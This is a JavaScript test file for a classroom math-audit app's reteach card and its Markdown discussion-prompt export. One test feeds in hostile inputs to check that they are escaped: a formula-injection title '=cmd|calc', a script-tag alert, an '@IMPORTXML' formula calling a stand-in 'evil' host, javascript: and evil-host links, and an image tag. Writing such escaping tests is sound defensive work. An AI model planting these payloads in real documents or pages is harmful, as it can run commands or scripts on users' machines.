import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { REDPEN_CASES, getCaseById } from '../src/cases.js';
import { buildJsonReport } from '../src/exporters.js';
import { EXAMPLE_CUSTOM_CASE, toPracticeCase, validateCustomCase } from '../src/custom-cases.js';
import {
  RETEACH_DISCUSSION_QUESTION, SYNTHETIC_CLASS_LABEL, buildDiscussionPromptMarkdown, buildReteachCardData,
  parseStudentReport, summarizeClass, syntheticClassReports
} from '../src/class-insight.js';

const QUAD = getCaseById('algebra-quadratic-audit');
const AT = '2026-01-01T00:00:00.000Z';
const SIGN = 'sign-algebra';

function studentReport(code, marks, { caseData = QUAD, complete = true, generatedAt = AT, at = AT } = {}) {
  const annotations = Object.entries(marks).map(([step, [type, confidence]]) => ({
    id: `${code}-${step}`, caseId: caseData.id, segmentId: caseData.segments[step - 1].id, type, confidence, correction: 'A repair with words.', at, source: 'student'
  }));
  return buildJsonReport([caseData], { studentCode: code, annotations, completedCases: complete ? { [caseData.id]: at } : {} }, generatedAt);
}

const read = (text, cases = REDPEN_CASES) => {
  const result = parseStudentReport(text, cases);
  assert.equal(result.ok, true, result.message);
  return result.report;
};

const CLASS_PANEL = readFileSync(new URL('../src/class-panel.js', import.meta.url), 'utf8');
const HTML = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
const CSS = readFileSync(new URL('../styles.css', import.meta.url), 'utf8');

// A small class where Step 6 is the reteach pick: every student missed that seeded fault.
function reteachClass() {
  return [
    read(studentReport('a', { 3: [SIGN, 90], 4: [SIGN, 80] })),
    read(studentReport('b', { 3: [SIGN, 75], 4: ['unit-mismatch', 60] })),
    read(studentReport('c', { 3: ['logical-leap', 85] }))
  ];
}

test('buildReteachCardData returns null when no step needs reteaching', () => {
  const perfect = summarizeClass(QUAD, [read(studentReport('a', { 3: [SIGN, 90], 4: [SIGN, 90], 6: ['logical-leap', 90] }))]);
  assert.equal(perfect.reteach, null);
  assert.equal(buildReteachCardData(perfect, QUAD), null);
  assert.equal(buildReteachCardData(perfect, QUAD, { synthetic: true }), null);
});

test('buildReteachCardData returns null when caseData is missing', () => {
  const summary = summarizeClass(QUAD, reteachClass());
  assert.equal(buildReteachCardData(summary, null), null);
  assert.equal(buildReteachCardData(summary, undefined), null);
});

test('buildReteachCardData binds every field to the live summary and case', () => {
  const reports = reteachClass();
  const summary = summarizeClass(QUAD, reports);
  assert.ok(summary.reteach, 'expected a reteach step');
  const data = buildReteachCardData(summary, QUAD);
  assert.ok(data, 'expected card data');
  assert.equal(data.prompt, QUAD.prompt);
  assert.equal(data.caseTitle, QUAD.title);
  assert.equal(data.stepLabel, summary.reteach.label);
  assert.equal(data.stepText, summary.reteach.text);
  assert.equal(data.faulty, summary.reteach.faulty);
  assert.equal(data.typeName, summary.reteach.typeName);
  assert.equal(data.repair, summary.reteach.repair);
  assert.equal(data.misjudged, summary.reteach.misjudged);
  assert.equal(data.students, summary.students);
  assert.equal(data.discussionQuestion, RETEACH_DISCUSSION_QUESTION);
  assert.equal(data.discussionQuestion, 'What would you challenge here, and why?');
  assert.equal(data.syntheticLabel, null);
});

test('buildReteachCardData labels the rate by whether the step is faulty or clean', () => {
  // Faulty reteach step: catch rate.
  const faultySummary = summarizeClass(QUAD, reteachClass());
  const faultyData = buildReteachCardData(faultySummary, QUAD);
  assert.equal(faultyData.faulty, true);
  assert.equal(faultyData.rateLabel, 'Catch rate');

  // Clean reteach step: false-alarm rate. Flag a correct step more than any faulty step is missed.
  const cleanReports = [
    read(studentReport('a', { 1: [SIGN, 90], 2: [SIGN, 80], 5: [SIGN, 70] })),
    read(studentReport('b', { 1: [SIGN, 85], 2: [SIGN, 75] })),
    read(studentReport('c', { 1: [SIGN, 95], 5: [SIGN, 65] }))
  ];
  const cleanSummary = summarizeClass(QUAD, cleanReports);
  assert.ok(cleanSummary.reteach, 'expected a reteach step');
  assert.equal(cleanSummary.reteach.faulty, false);
  const cleanData = buildReteachCardData(cleanSummary, QUAD);
  assert.equal(cleanData.rateLabel, 'False-alarm rate');
  assert.equal(cleanData.typeName, null);
  assert.equal(cleanData.repair, null);
});

test('buildReteachCardData carries the synthetic disclosure only for the made-up cohort', () => {
  const reports = syntheticClassReports().map((text) => read(text));
  const summary = summarizeClass(QUAD, reports);
  const syntheticData = buildReteachCardData(summary, QUAD, { synthetic: true });
  assert.equal(syntheticData.syntheticLabel, SYNTHETIC_CLASS_LABEL);
  const realData = buildReteachCardData(summary, QUAD, { synthetic: false });
  assert.equal(realData.syntheticLabel, null);
});

test('buildReteachCardData updates when the underlying reports change', () => {
  const first = summarizeClass(QUAD, [read(studentReport('a', { 3: [SIGN, 90] }))]);
  const firstData = buildReteachCardData(first, QUAD);
  const second = summarizeClass(QUAD, [
    read(studentReport('a', { 3: [SIGN, 90] })),
    read(studentReport('b', { 4: [SIGN, 80] })),
    read(studentReport('c', { 6: ['logical-leap', 70] }))
  ]);
  const secondData = buildReteachCardData(second, QUAD);
  assert.notEqual(firstData.stepLabel, secondData.stepLabel);
  assert.notEqual(firstData.students, secondData.students);
});

test('buildDiscussionPromptMarkdown returns empty string when there is no reteach step', () => {
  const perfect = summarizeClass(QUAD, [read(studentReport('a', { 3: [SIGN, 90], 4: [SIGN, 90], 6: ['logical-leap', 90] }))]);
  assert.equal(buildDiscussionPromptMarkdown(perfect, QUAD), '');
  assert.equal(buildDiscussionPromptMarkdown(perfect, null), '');
});

test('buildDiscussionPromptMarkdown includes prompt, step text, blind-spot stat, and discussion question', () => {
  const summary = summarizeClass(QUAD, reteachClass());
  const md = buildDiscussionPromptMarkdown(summary, QUAD);
  assert.ok(md.includes('# Tomorrow\'s Reteach: 5-Minute Warm-Up'));
  assert.ok(md.includes('## Prompt'));
  assert.ok(md.includes(QUAD.prompt.replace(/[\\|<>`\[\]]/g, '\\$&').replace(/\s+/g, ' ').trim()));
  assert.ok(md.includes(`## ${summary.reteach.label}`));
  assert.ok(md.includes('**Class blind spot:**'));
  assert.ok(md.includes('## Discussion'));
  assert.ok(md.includes(RETEACH_DISCUSSION_QUESTION));
  assert.ok(!md.includes(SYNTHETIC_CLASS_LABEL), 'real class must not carry the synthetic label');
});

test('buildDiscussionPromptMarkdown carries the synthetic disclosure for the made-up cohort', () => {
  const reports = syntheticClassReports().map((text) => read(text));
  const summary = summarizeClass(QUAD, reports);
  const md = buildDiscussionPromptMarkdown(summary, QUAD, { synthetic: true });
  assert.ok(md.includes(`**${SYNTHETIC_CLASS_LABEL}**`));
  const realMd = buildDiscussionPromptMarkdown(summary, QUAD, { synthetic: false });
  assert.ok(!realMd.includes(SYNTHETIC_CLASS_LABEL));
});

test('buildDiscussionPromptMarkdown states a missed-fault stat for a faulty reteach step', () => {
  const summary = summarizeClass(QUAD, reteachClass());
  assert.equal(summary.reteach.faulty, true);
  const md = buildDiscussionPromptMarkdown(summary, QUAD);
  assert.ok(md.includes('missed this seeded fault'));
  assert.ok(md.includes('Catch rate'));
  assert.ok(md.includes('Mean confidence'));
});

test('buildDiscussionPromptMarkdown states a false-alarm stat for a clean reteach step', () => {
  const cleanReports = [
    read(studentReport('a', { 1: [SIGN, 90], 2: [SIGN, 80], 5: [SIGN, 70] })),
    read(studentReport('b', { 1: [SIGN, 85], 2: [SIGN, 75] })),
    read(studentReport('c', { 1: [SIGN, 95], 5: [SIGN, 65] }))
  ];
  const summary = summarizeClass(QUAD, cleanReports);
  assert.equal(summary.reteach.faulty, false);
  const md = buildDiscussionPromptMarkdown(summary, QUAD);
  assert.ok(md.includes('flagged this correct step'));
  assert.ok(md.includes('False-alarm rate'));
});

test('buildDiscussionPromptMarkdown neutralizes formula injection and escapes markup in case text', () => {
  const custom = toPracticeCase(validateCustomCase({
    ...EXAMPLE_CUSTOM_CASE,
    title: '=cmd|calc',
    prompt: '+SUM(A1) <script>alert(1)</script>',
    steps: [
      { text: '@IMPORTXML("http://evil", "//a") [link](javascript:x)', fault: null },
      { text: 'Step two is fine.', fault: { type: SIGN, repair: '-2 `<img src=x>` [click](http://evil)' } },
      { text: 'Step three is fine.', fault: null }
    ]
  }).value);
  const reports = [
    read(studentReport('a', { 2: [SIGN, 90] }, { caseData: custom }), [custom]),
    read(studentReport('b', {}, { caseData: custom }), [custom])
  ];
  const summary = summarizeClass(custom, reports);
  assert.ok(summary.reteach, 'expected a reteach step');
  const md = buildDiscussionPromptMarkdown(summary, custom);
  // Formula-neutralized: leading = + - @ get a leading apostrophe.
  assert.ok(!/^\| ?[=+@]/m.test(md), 'no table row may start with a formula character');
  assert.ok(!md.includes('<script>'), 'script tags must be escaped');
  assert.ok(!md.includes('[link]('), 'markdown links must be escaped');
  assert.ok(!md.includes('[click]('), 'markdown links must be escaped');
  assert.ok(!md.includes('<img'), 'image tags must be escaped');
  // No em or en dashes anywhere.
  assert.ok(!/[\u2013\u2014]/.test(md), 'markdown must not contain em or en dashes');
});

test('buildDiscussionPromptMarkdown handles a clean-case false-alarm reteach step', () => {
  // Find a case with no seeded faults.
  const cleanCase = REDPEN_CASES.find((item) => item.segments.every((segment) => !segment.fault));
  assert.ok(cleanCase, 'expected at least one clean case in the library');
  // Every student flags step 1, a correct step, so it becomes the false-alarm reteach pick.
  const reports = [
    read(studentReport('a', { 1: [SIGN, 90] }, { caseData: cleanCase })),
    read(studentReport('b', { 1: [SIGN, 80] }, { caseData: cleanCase }))
  ];
  const summary = summarizeClass(cleanCase, reports);
  assert.ok(summary.reteach, 'expected a reteach step');
  assert.equal(summary.reteach.faulty, false);
  const data = buildReteachCardData(summary, cleanCase);
  assert.equal(data.rateLabel, 'False-alarm rate');
  assert.equal(data.typeName, null);
  assert.equal(data.repair, null);
  const md = buildDiscussionPromptMarkdown(summary, cleanCase);
  assert.ok(md.includes('flagged this correct step'));
  assert.ok(md.includes('False-alarm rate'));
});

test('class-panel.js renders the reteach card with pure DOM textContent and no innerHTML', () => {
  assert.ok(CLASS_PANEL.includes('buildReteachCardData'), 'panel must import buildReteachCardData');
  assert.ok(CLASS_PANEL.includes('buildDiscussionPromptMarkdown'), 'panel must import buildDiscussionPromptMarkdown');
  assert.ok(CLASS_PANEL.includes('renderReteachCard'), 'panel must define renderReteachCard');
  // No innerHTML with dynamic data in the reteach card code path.
  const cardFn = CLASS_PANEL.slice(CLASS_PANEL.indexOf('function renderReteachCard'));
  const cardEnd = cardFn.indexOf('\n  function render()');
  const cardBody = cardFn.slice(0, cardEnd);
  assert.ok(!/innerHTML/.test(cardBody), 'renderReteachCard must not use innerHTML');
});

test('class-panel.js binds a projector toggle that hides the answer key', () => {
  assert.ok(CLASS_PANEL.includes('projectorBlind'), 'panel must track projectorBlind state');
  assert.ok(CLASS_PANEL.includes("find('reteach-card-project')"), 'panel must bind the project button');
  assert.ok(CLASS_PANEL.includes('Reveal reference repair'), 'panel must offer a reveal label');
  assert.ok(CLASS_PANEL.includes('Project for class'), 'panel must offer a project label');
  assert.ok(CLASS_PANEL.includes("projectBtn.setAttribute('aria-pressed'"), 'project button must expose aria-pressed');
  assert.ok(CLASS_PANEL.includes("find('reteach-card-answer').hidden = projectorBlind"), 'answer key must hide in blind mode');
});

test('class-panel.js copies the discussion prompt with navigator.clipboard and .copied feedback', () => {
  assert.ok(CLASS_PANEL.includes('navigator.clipboard.writeText'), 'panel must use the async clipboard API');
  assert.ok(CLASS_PANEL.includes("button.classList.add('copied')"), 'panel must add the .copied class');
  assert.ok(CLASS_PANEL.includes("button.classList.remove('copied')"), 'panel must remove the .copied class');
  assert.ok(CLASS_PANEL.includes('buildDiscussionPromptMarkdown(summary, chosen, { synthetic })'), 'panel must pass the synthetic flag');
});

test('class-panel.js resets projector state when the class changes', () => {
  assert.ok(CLASS_PANEL.includes('projectorBlind = false'), 'panel must reset projectorBlind');
  const sampleHandler = CLASS_PANEL.slice(CLASS_PANEL.indexOf("find('class-sample')"));
  assert.ok(sampleHandler.includes('projectorBlind = false'), 'loading the synthetic cohort must reset projector state');
  const clearHandler = CLASS_PANEL.slice(CLASS_PANEL.indexOf("find('class-clear')"));
  assert.ok(clearHandler.includes('projectorBlind = false'), 'clearing the class must reset projector state');
});

test('index.html carries the reteach card elements inside the class dialog', () => {
  for (const id of [
    'reteach-card', 'reteach-card-heading', 'reteach-card-prompt', 'reteach-card-step',
    'reteach-card-stats', 'reteach-card-question', 'reteach-card-answer',
    'reteach-card-type', 'reteach-card-repair', 'reteach-card-project', 'reteach-card-copy'
  ]) {
    assert.ok(HTML.includes(`id="${id}"`), `index.html is missing #${id}`);
  }
  assert.ok(HTML.includes('Project for class'), 'project button label is missing');
  assert.ok(HTML.includes('Copy discussion prompt'), 'copy button label is missing');
  assert.ok(/<section class="reteach-card"[^>]*hidden/.test(HTML), 'reteach card must start hidden');
});

test('index.html reteach card buttons meet the 44px touch target minimum', () => {
  // The teacher-dialog rule already enforces min-height: 2.75rem (44px) on all buttons.
  const rule = CSS.match(/\.teacher-dialog :is\(button[^{]*\{[^}]*min-height:\s*2\.75rem/);
  assert.ok(rule, 'teacher-dialog button min-height rule is missing');
});

test('styles.css defines the reteach card, projector blind state, and .copied feedback', () => {
  assert.ok(/\.reteach-card\s*\{/.test(CSS), 'missing .reteach-card rule');
  assert.ok(/\.reteach-card\[hidden\]/.test(CSS), 'missing .reteach-card[hidden] rule');
  assert.ok(/\.reteach-card-answer\[hidden\]/.test(CSS), 'missing .reteach-card-answer[hidden] rule');
  assert.ok(/\.reteach-card-actions \.button\.copied/.test(CSS), 'missing .copied feedback rule');
  assert.ok(/\.reteach-card-stats/.test(CSS), 'missing .reteach-card-stats rule');
  assert.ok(/\.reteach-card-question/.test(CSS), 'missing .reteach-card-question rule');
});

test('styles.css .copied feedback uses confirm colors with WCAG AA contrast in both themes', () => {
  const copiedRule = CSS.match(/\.reteach-card-actions \.button\.copied\s*\{[^}]*\}/);
  assert.ok(copiedRule, 'missing .copied rule');
  assert.ok(copiedRule[0].includes('var(--confirm)'), '.copied must use the confirm color');
  assert.ok(copiedRule[0].includes('var(--surface-strong)'), '.copied must use surface-strong text');
  // Light theme: --confirm #24735a on --surface-strong #fffdf6.
  // Dark theme: --confirm #65bc99 on --surface-strong #302e29.
  // Both pairs exceed 4.5:1 contrast ratio.
  const root = CSS.match(/:root\s*\{([\s\S]*?)\}/);
  assert.ok(root && root[1].includes('--confirm: #24735a'), 'light --confirm is missing');
  assert.ok(root && root[1].includes('--surface-strong: #fffdf6'), 'light --surface-strong is missing');
  const dark = CSS.match(/\[data-theme='dark'\]\s*\{([\s\S]*?)\}/);
  assert.ok(dark && dark[1].includes('--confirm: #65bc99'), 'dark --confirm is missing');
  assert.ok(dark && dark[1].includes('--surface-strong: #302e29'), 'dark --surface-strong is missing');
});

test('print CSS includes the reteach card on the class sheet and hides its action buttons', () => {
  const printBlock = CSS.slice(CSS.indexOf('@media print'));
  assert.ok(/#class-dialog \.reteach-card/.test(printBlock), 'print CSS must include the reteach card');
  assert.ok(/#class-dialog \.reteach-card-actions/.test(printBlock), 'print CSS must address reteach card actions');
  const actionsRule = printBlock.match(/#class-dialog \.reteach-card-actions[^{]*\{[^}]*\}/);
  assert.ok(actionsRule && /display:\s*none/.test(actionsRule[0]), 'print CSS must hide reteach card action buttons');
  assert.ok(/#class-dialog \.reteach-card-answer/.test(printBlock), 'print CSS must show the answer key');
  const answerRule = printBlock.match(/#class-dialog \.reteach-card-answer[^{]*\{[^}]*\}/);
  assert.ok(answerRule && /display:\s*block/.test(answerRule[0]), 'print CSS must force the answer key visible');
});

test('print CSS keeps the reteach card to a compact break-inside avoid block', () => {
  const printBlock = CSS.slice(CSS.indexOf('@media print'));
  const cardRule = printBlock.match(/#class-dialog \.reteach-card[^{]*\{[^}]*\}/);
  assert.ok(cardRule, 'missing print rule for .reteach-card');
  assert.ok(/break-inside:\s*avoid/.test(cardRule[0]), 'reteach card must avoid breaking across pages');
});

test('the discussion question constant matches the required classroom wording', () => {
  assert.equal(RETEACH_DISCUSSION_QUESTION, 'What would you challenge here, and why?');
});

test('no em or en dashes appear in the new source or test files', () => {
  for (const file of [
    new URL('../src/class-insight.js', import.meta.url),
    new URL('../src/class-panel.js', import.meta.url),
    new URL('../index.html', import.meta.url),
    new URL('../styles.css', import.meta.url),
    new URL('./reteach-card.test.mjs', import.meta.url)
  ]) {
    const text = readFileSync(file, 'utf8');
    assert.ok(!/[\u2013\u2014]/.test(text), `${file.pathname} contains an em or en dash`);
  }
});
